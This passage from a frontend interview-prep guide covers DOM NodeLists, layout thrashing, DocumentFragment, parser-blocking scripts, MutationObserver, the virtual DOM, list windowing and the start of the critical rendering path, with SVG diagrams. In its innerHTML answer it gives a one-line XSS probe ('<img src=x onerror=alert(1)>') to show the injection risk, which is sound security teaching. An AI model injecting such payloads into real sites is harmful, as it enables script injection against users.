  <text x="14" y="114" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">i = 1</text>
  <rect x="66" y="96" width="46" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="89.0" y="114.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">B</text>
  <text x="89" y="138" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">0</text>
  <rect x="112" y="96" width="46" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="135.0" y="114.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C</text>
  <text x="135" y="138" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">1</text>
  <rect x="158" y="96" width="46" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="181.0" y="114.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">D</text>
  <text x="181" y="138" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">2</text>
  <text x="218" y="114" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">removes C</text>
  <text x="14" y="176" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">i = 2</text>
  <rect x="66" y="158" width="46" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="89.0" y="176.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">B</text>
  <text x="89" y="200" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">0</text>
  <rect x="112" y="158" width="46" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="135.0" y="176.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">D</text>
  <text x="135" y="200" text-anchor="middle" font-size="10.5" fill="currentColor" fill-opacity=".85">1</text>
  <text x="172" y="176" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">length is 2: loop ends</text>
  <text x="200" y="237" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Each removal shifts the rest left, so B and D survive.</text>
  <text x="200" y="254" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">querySelectorAll gives a snapshot that does not shift.</text>
</svg>
```

Fixes: use the **static** `querySelectorAll` (snapshot survives mutation), iterate backwards, or `Array.from(...)` to copy. Live lists have a use (they stay current without re-querying) but they surprise people. Knowing which API returns which is a strong DOM-fluency signal.

### Q7. Why is DOM manipulation "expensive"? Show a slow pattern and a fast one.

DOM writes aren't plain field assignments — they can invalidate layout, and reading layout properties forces the browser to **synchronously recompute** it. Mixing many small, attached mutations with layout reads makes the browser reflow repeatedly.

Slow — appending nodes one at a time, each attached to the live tree:

```javascript
const ul = document.querySelector('ul');
for (let i = 0; i < 1000; i++) {
  const li = document.createElement('li');
  li.textContent = `Item ${i}`;
  ul.append(li); // touches the live, rendered tree 1000 times
}
```

Fast — build off-document in a `DocumentFragment`, attach once:

```javascript
const frag = document.createDocumentFragment();
for (let i = 0; i < 1000; i++) {
  const li = document.createElement('li');
  li.textContent = `Item ${i}`;
  frag.append(li); // not in the rendered tree → no per-item reflow
}
ul.append(frag); // ONE insertion into the live DOM
```

The principle — **batch writes, minimize touches to the live tree** — is the DOM face of the reflow/layout-thrashing story in the performance topic.

### Q8. What is layout thrashing and how do you avoid it?

**Layout thrashing** (forced synchronous reflow) is interleaving DOM *writes* with *reads of layout-dependent properties*, forcing the browser to recompute layout on every iteration:

```javascript
// BAD: read (offsetHeight) forces layout AFTER each write → N reflows
for (const el of boxes) {
  const h = el.offsetHeight;      // read → forces layout (flush pending writes)
  el.style.height = h * 2 + 'px'; // write → invalidates layout again
}
```

Every read of `offsetHeight`/`offsetTop`/`getBoundingClientRect`/`scrollTop` after a pending write forces the browser to flush and recompute layout *right now*. Fix by **batching all reads first, then all writes**:

```javascript
// GOOD: one layout for all reads, then writes that invalidate once
const heights = boxes.map(el => el.offsetHeight); // all reads
boxes.forEach((el, i) => { el.style.height = heights[i] * 2 + 'px'; }); // all writes
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 232" role="img" aria-label="Interleaved reads and writes force a layout each time, batched reads and writes force one" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Layout thrashing: a reflow per read</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Read, write, read, write</text>
  <rect x="14" y="50" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="30.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">R</text>
  <rect x="48" y="50" width="52" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="74.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">layout</text>
  <rect x="102" y="50" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="118.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">W</text>
  <rect x="138" y="50" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="154.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">R</text>
  <rect x="172" y="50" width="52" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="198.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">layout</text>
  <rect x="226" y="50" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="242.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">W</text>
  <rect x="262" y="50" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="278.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">R</text>
  <rect x="296" y="50" width="52" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="322.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">layout</text>
  <rect x="350" y="50" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="366.0" y="67.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">W</text>
  <text x="14" y="94" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Every write invalidates layout; the next read forces it again.</text>
  <text x="14" y="126" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">All reads, then all writes</text>
  <rect x="14" y="134" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="30.0" y="151.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">R</text>
  <rect x="48" y="134" width="52" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="74.0" y="151.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">layout</text>
  <rect x="102" y="134" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="118.0" y="151.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">R</text>
  <rect x="136" y="134" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="152.0" y="151.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">R</text>
  <rect x="170" y="134" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="186.0" y="151.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">W</text>
  <rect x="204" y="134" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="220.0" y="151.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">W</text>
  <rect x="238" y="134" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="254.0" y="151.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">W</text>
  <text x="14" y="178" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">One layout serves all the reads.</text>
  <text x="200" y="207" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">R: read offsetHeight. W: write style.height.</text>
  <text x="200" y="224" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Three boxes shown; N boxes means N reflows.</text>
</svg>
```

For visual changes, do writes in `requestAnimationFrame` so they land before the next paint. Libraries call this "read/write batching." It's one of the highest-yield runtime-performance fixes and a favorite senior question.

### Q9. What is a DocumentFragment and when do you reach for one?

A **`DocumentFragment`** is a minimal, standalone container node that is **not part of the rendered document**. You append children to it freely — no reflow, no paint, because it's off-screen — and when you insert the fragment into the live DOM, its *children* are moved in (the fragment wrapper itself disappears) in a **single** operation.

```javascript
const frag = document.createDocumentFragment();
options.forEach(text => {
  const opt = document.createElement('option');
  opt.textContent = text;
  frag.append(opt);
});
select.append(frag); // one insertion into the live DOM — not N
```

Reach for it when you're building a chunk of DOM to insert at once (list rows, table bodies, option lists). It's the vanilla-JS batching primitive that predates virtual DOMs. Note that modern engines optimize `innerHTML`-based construction well too, but `DocumentFragment` keeps you in node-object land (safe from HTML-injection, keeps event listeners) — relevant to the XSS discussion in Browser Security.

### Q10. How do you traverse and search the DOM efficiently?

The core APIs:

```javascript
// Searching from a root (document or any element):
document.getElementById('main');        // fastest single lookup, id-indexed
el.querySelector('.card > h2');         // first match, CSS selector, static
el.querySelectorAll('li');              // all matches, STATIC NodeList

// Structural traversal (element-only, skips text nodes):
el.parentElement;
el.children;                            // live HTMLCollection
el.firstElementChild / lastElementChild;
el.nextElementSibling / previousElementSibling;
el.closest('.container');               // walk UP to nearest matching ancestor
el.matches('.active');                  // boolean test
```

Efficiency notes: **scope your queries** — `container.querySelector(...)` searches a subtree, not the whole document. Cache results instead of re-querying in loops. `getElementById` is index-backed and fastest for a known id. `closest()` is the idiomatic way to find an ancestor (crucial for **event delegation** — Q from the Events topic). Prefer `querySelectorAll` (static) when you'll mutate during iteration.

### Q11. How does a synchronous `<script>` affect DOM parsing?

A plain `<script src="...">` is **parser-blocking**: when the parser hits it, it *stops building the DOM*, downloads the script (if external), executes it in V8, and only then resumes parsing. The rationale is that the script might call `document.write` or read/modify the DOM built so far, so the browser can't safely continue.

```html
<p>Before</p>
<script src="big.js"></script>  <!-- parser halts here: download + run before continuing -->
<p>After</p>                     <!-- this <p> isn't in the DOM until big.js finishes -->
```

Consequences: a slow script in `<head>` delays the entire DOM (and first paint). The fixes preview the rendering-path topic:
- **`defer`** — download in parallel, execute *after* parsing completes, in order. Best default for scripts that need the DOM.
- **`async`** — download in parallel, execute as soon as ready (order not guaranteed). For independent scripts (analytics).
- **`type="module"`** — deferred by default.

The senior habit: never put render-blocking synchronous scripts in `<head>` without `defer`/`async`.

### Q12. What's the difference between `textContent`, `innerText`, and `innerHTML`? Which is safe?

```javascript
el.textContent = userInput; // sets raw text; no HTML parsing → XSS-SAFE, fast
el.innerHTML  = userInput;  // PARSES as HTML → executes markup → XSS RISK
el.innerText;               // rendered text — triggers reflow, respects CSS visibility
```

- **`textContent`** — gets/sets the raw text of all descendant text nodes. Doesn't parse HTML, doesn't force layout, ignores styling. **Use this for untrusted content** — it's XSS-safe because `<script>` becomes literal text.
- **`innerHTML`** — serializes to / parses from an HTML string. Powerful but **dangerous with user input**: `el.innerHTML = '<img src=x onerror=alert(1)>'` executes. Only use with trusted or sanitized content.
- **`innerText`** — like textContent but reflects *rendered* text (respects `display:none`, triggers a reflow to compute visibility). Slower; rarely what you want programmatically.

The security rule (cross-ref Browser Security / the Security primer): **default to `textContent`; use `innerHTML` only with sanitized input**, ideally via a sanitizer or Trusted Types.

### Q13. What is the difference between the DOM in DevTools and "View Source"?

**View Source** shows the **original HTML bytes** the server sent — the raw text before parsing, before any JS runs. The **DevTools Elements panel** shows the **live DOM tree** as it currently exists — after the parser's fix-ups and after every JS mutation.

They differ whenever:
- The parser corrected invalid markup (added `<tbody>`, closed tags).
- JavaScript added/removed/changed nodes after load (SPA content, hydration, dynamic lists).
- Framework-rendered content: View Source of a client-rendered SPA often shows an near-empty `<div id="root">`, while Elements shows the full rendered tree.

This is a practical, revealing question: it confirms you understand that the DOM is *derived and mutable*, not the source. It's also why "the page is empty in View Source" is normal for CSR apps and matters for SEO — a preview of the rendering-strategies (CSR vs SSR) topic.

### Q14. How would you observe DOM changes without polling?

Use a **`MutationObserver`** — it asynchronously notifies you when nodes are added/removed, attributes change, or text changes, batching mutations into microtask-timed callbacks (no polling, no layout thrash):

```javascript
const observer = new MutationObserver((mutations) => {
  for (const m of mutations) {
    if (m.type === 'childList') handleAddedNodes(m.addedNodes);
  }
});
observer.observe(targetNode, { childList: true, subtree: true, attributes: true });
// later: observer.disconnect();  // ALWAYS clean up to avoid leaks
```

Use cases: reacting to third-party/CMS DOM injection, auto-enhancing dynamically added elements, detecting when a node you need appears. Related observers worth naming: **IntersectionObserver** (element enters viewport — powers lazy-loading and infinite scroll) and **ResizeObserver** (element size changes). All three replace expensive `scroll`/`resize`/`setInterval` polling with efficient, batched callbacks. Remember to `disconnect()` — a live observer holding node references is a **memory leak** (a runtime-performance topic).

### Q15. What is the "virtual DOM" and is it part of the browser?

**No — the virtual DOM is not a browser concept.** It's a **library technique** (React popularized it) where the framework keeps a lightweight JavaScript-object *description* of what the UI should look like. On a state change it builds a new description, **diffs** it against the previous one, and computes the **minimal set of real DOM mutations** to apply. The goal is to avoid manual, error-prone imperative DOM code and to batch/minimize the expensive real-DOM operations from Q7.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 256" role="img" aria-label="A library compares the previous and new descriptions and applies only the changed node to the real DOM" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Virtual DOM: describe, diff, patch</text>
  <text x="74" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Previous</text>
  <text x="326" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">New</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="74.0,72.0 48.0,94.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="74.0,72.0 100.0,94.0"/>
  <circle cx="74" cy="62" r="10" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="48" cy="104" r="10" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="100" cy="104" r="10" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="326.0,72.0 300.0,94.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="326.0,72.0 352.0,94.0"/>
  <circle cx="326" cy="62" r="10" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="300" cy="104" r="10" fill="currentColor" fill-opacity="0.1" stroke="currentColor" stroke-opacity=".6" stroke-width="1.4"/>
  <circle cx="352" cy="104" r="10" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.4"/>
  <rect x="160" y="66" width="80" height="34" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="200.0" y="87.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">diff</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="114.0,83.0 153.0,83.0"/>
  <path d="M160.0,83.0L153.0,87.0L153.0,79.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="286.0,83.0 247.0,83.0"/>
  <path d="M240.0,83.0L247.0,79.0L247.0,87.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="124" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">plain JS objects</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="200.0,132.0 200.0,165.0"/>
  <path d="M200.0,172.0L196.0,165.0L204.0,165.0Z" fill="var(--accent)"/>
  <text x="210" y="156" text-anchor="start" font-size="11.5" fill="var(--accent)">only the changes</text>
  <rect x="110" y="172" width="180" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200.0" y="193.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Real DOM</text>
  <text x="200" y="231" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A library technique, not a browser feature.</text>
  <text x="200" y="248" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The real DOM is the costly part, so writes are kept few.</text>
</svg>
```

Framing for an interview (framework-agnostic): the real DOM is the expensive resource; a virtual DOM is one strategy for *minimizing writes* to it. It's not automatically faster than hand-tuned direct DOM code — the win is developer ergonomics plus "good enough" batching. Other frameworks skip it entirely: Svelte compiles to direct DOM updates, and fine-grained-reactivity libraries (Solid, Vue's reactivity) update precise nodes without a diff. So the virtual DOM is *a* solution to "DOM mutation is costly," not *the* solution, and definitely not something the browser provides.

### Q16. You append 10,000 rows and the page freezes. Diagnose and fix.

Two problems compound: (1) building/inserting 10k nodes does a lot of main-thread work and reflow; (2) even done efficiently, rendering 10k nodes is expensive for the browser to lay out and paint, and holds memory.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 262" role="img" aria-label="Of ten thousand rows only those in the viewport and a small buffer are real DOM nodes" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Windowing: only visible rows exist</text>
  <rect x="40" y="34" width="130" height="11" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="40" y="47" width="130" height="11" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="40" y="60" width="130" height="11" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="40" y="73" width="130" height="11" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="40" y="86" width="130" height="11" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="40" y="99" width="130" height="11" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="40" y="112" width="130" height="11" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="40" y="125" width="130" height="11" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="40" y="138" width="130" height="11" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="40" y="151" width="130" height="11" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="40" y="164" width="130" height="11" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="40" y="177" width="130" height="11" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="40" y="190" width="130" height="11" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="40" y="203" width="130" height="11" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <rect x="30" y="96.5" width="150" height="55" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="180.0,125.0 207.0,125.0"/>
  <path d="M214.0,125.0L207.0,129.0L207.0,121.0Z" fill="var(--accent)"/>
  <text x="220" y="122" text-anchor="start" font-size="12.5" font-weight="600" fill="var(--accent)">viewport: ~30 rows</text>
  <text x="220" y="139" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">real nodes, on screen</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="170.0,91.0 207.0,91.0"/>
  <path d="M214.0,91.0L207.0,95.0L207.0,87.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="220" y="95" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">buffer: real nodes</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="170.0,52.0 207.0,52.0"/>
  <path d="M214.0,52.0L207.0,56.0L207.0,48.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="220" y="56" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">the rest: not in the DOM</text>
  <text x="220" y="192" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">10,000 rows of data</text>
  <text x="200" y="237" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">As the user scrolls, nodes are recycled for new rows.</text>
  <text x="200" y="254" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The browser lays out and paints a small tree.</text>
</svg>
```

Diagnosis path: is the freeze in *construction* (JS building/attaching nodes — profile the long task) or in *rendering* (layout/paint of a huge tree)? Usually both.

Fixes, in order of impact:
- **Don't render 10k nodes at all — virtualize/window.** Render only the ~30 rows in the viewport plus a buffer, recycling nodes as the user scrolls (react-window, TanStack Virtual, or hand-rolled with IntersectionObserver). This is the real fix; the DOM should hold what's visible.
- If you must insert many, **batch with a `DocumentFragment`** (Q9) and insert once.
- **Chunk the work** across frames (`requestAnimationFrame` or `scheduler.postTask`) so you don't block one long task — yield to keep the page responsive.
- Consider **`content-visibility: auto`** to let the browser skip layout/paint of off-screen content.

The headline answer interviewers want: **windowing.** The best DOM operation is the one you don't do — keep the tree small. This is the DOM entry point to list virtualization in the runtime-performance topic.

## The Critical Rendering Path

### Summary

**What this topic covers**

The exact sequence of steps the browser runs to turn your HTML, CSS, and JavaScript into pixels — and, more importantly, what *blocks* each step so you can make the first paint happen sooner. The **Critical Rendering Path (CRP)** is the pipeline: parse **HTML → DOM**, parse **CSS → CSSOM**, combine **DOM + CSSOM → render tree**, run **layout (reflow)** to compute geometry, **paint** to record pixels per layer, and **composite** the layers on the GPU into the frame you see. This topic explains *why* **CSS is render-blocking**, *why* a synchronous `<script>` is **parser-blocking**, how **`defer`/`async`/`module`** change script timing, and what levers get pixels on screen faster (minimizing critical resources, inlining critical CSS, deferring JS). Per the primer's stance, CSS appears here only as a **browser mechanism** (CSSOM, render-blocking, reflow) — not as a styling tutorial. The 16 questions walk from "name the steps" to "diagnose why first paint is slow and fix it."

**Mental model**

Think of the CRP as an assembly line with two feeder tracks that must *both* finish before assembly starts. Track one: HTML streams in and the parser builds the **DOM**. Track two: CSS is fetched and parsed into the **CSSOM**. The browser won't build the **render tree** — and therefore won't paint anything meaningful — until it has *both* a DOM and a CSSOM, because it can't know what a node looks like (or whether it's even visible) without the computed styles. That's the crux of "**CSS is render-blocking**": an unstyled flash is considered worse than a short delay, so the browser waits for CSS before first paint. Layered on top: a synchronous `<script>` can *pause* DOM construction (it might change the DOM), and because scripts can read styles, a script will also *wait* for pending CSS above it. So the two feeder tracks interfere. The senior mental move: identify the **critical resources** (the HTML, the render-blocking CSS, any parser-blocking JS) on the path to first paint, and shrink/defer/parallelize them. Everything else — images, below-the-fold content, non-critical JS — should get out of the way of that first frame.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 311" role="img" aria-label="HTML becomes the DOM and CSS becomes the CSSOM; both are needed for the render tree, then layout, paint and composite; a synchronous script pauses the parser and waits for CSS" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">Two tracks must both finish</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="42" width="110" height="30" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="65" y="61.1" text-anchor="middle">HTML</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="280" y="42" width="110" height="30" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="335" y="61.1" text-anchor="middle">CSS</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="134" width="110" height="30" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="65" y="153.1" text-anchor="middle">DOM</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="280" y="134" width="110" height="30" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="335" y="153.1" text-anchor="middle">CSSOM</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="65,72 65,124"/>
  <path fill="currentColor" fill-opacity=".8" d="M65,132L60.5,124L69.5,124Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="335,72 335,124"/>
  <path fill="currentColor" fill-opacity=".8" d="M335,132L330.5,124L339.5,124Z"/>
  <rect fill="none" stroke="var(--accent)" stroke-width="1.6" stroke-dasharray="4 3" x="150" y="86" width="100" height="32" rx="8"/>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="200" y="106.1" text-anchor="middle">Sync script</text>
  <polyline stroke="var(--accent)" stroke-width="1.6" stroke-dasharray="4 3" fill="none" points="150,102 77,102"/>
  <path fill="var(--accent)" d="M69,102L77,97.5L77,106.5Z"/>
  <polyline stroke="var(--accent)" stroke-width="1.6" stroke-dasharray="4 3" fill="none" points="331,102 260,102"/>
  <path fill="var(--accent)" d="M252,102L260,97.5L260,106.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="110" y="95" text-anchor="middle">pauses</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="292" y="95" text-anchor="middle">waits for</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="140" y="176" width="120" height="30" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="195.1" text-anchor="middle">Render tree</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="65,164 65,191 130,191"/>
  <path fill="var(--accent)" d="M138,191L130,195.5L130,186.5Z"/>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="335,164 335,191 270,191"/>
  <path fill="var(--accent)" d="M262,191L270,186.5L270,195.5Z"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="200,206 200,221 65,221 65,228"/>
  <path fill="currentColor" fill-opacity=".8" d="M65,236L60.5,228L69.5,228Z"/>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="238" width="110" height="42" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="65" y="255.6" text-anchor="middle">Layout</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="65" y="270.6" text-anchor="middle">geometry</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="145" y="238" width="110" height="42" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="255.6" text-anchor="middle">Paint</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="270.6" text-anchor="middle">draw commands</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="280" y="238" width="110" height="42" rx="8"/>
